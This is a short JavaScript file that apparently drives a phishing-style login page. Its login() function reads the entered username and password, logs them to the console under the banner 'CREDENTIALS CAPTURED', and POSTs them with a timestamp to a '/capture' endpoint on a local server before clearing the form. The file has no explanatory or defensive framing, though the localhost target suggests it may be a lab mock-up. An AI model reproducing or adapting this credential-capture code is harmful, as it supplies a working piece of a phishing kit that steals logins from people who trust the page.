const SERVER_URL = 'http://localhost:3000';

if (window.location.origin !== SERVER_URL) {
  window.location.href = SERVER_URL + window.location.pathname;
}

function login() {
  const username = document.getElementById('username').value;
  const password = document.getElementById('password').value;

  if (username && password) {
    // Log to browser console
    console.log('=== CREDENTIALS CAPTURED ===');
    console.log('Username:', username);
    console.log('Password:', password);
    console.log('Timestamp:', new Date().toISOString());
    console.log('============================');

    // Send to server
    console.log('Posting to', SERVER_URL + '/capture');
    fetch(SERVER_URL + '/capture', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        username,
        password,
        timestamp: new Date().toISOString()
      }),
      mode: 'cors'
    })
      .then(response => {
        if (!response.ok) {
          throw new Error('Server responded with status ' + response.status);
        }
        return response.json();
      })
      .then(data => {
        console.log('Server response:', data);
      })
      .catch(err => {
        console.error('Fetch error:', err);
      });

    // Clear the form
    document.getElementById('username').value = '';
    document.getElementById('password').value = '';
  } else {
    console.log('Please enter both username and password.');
  }
}
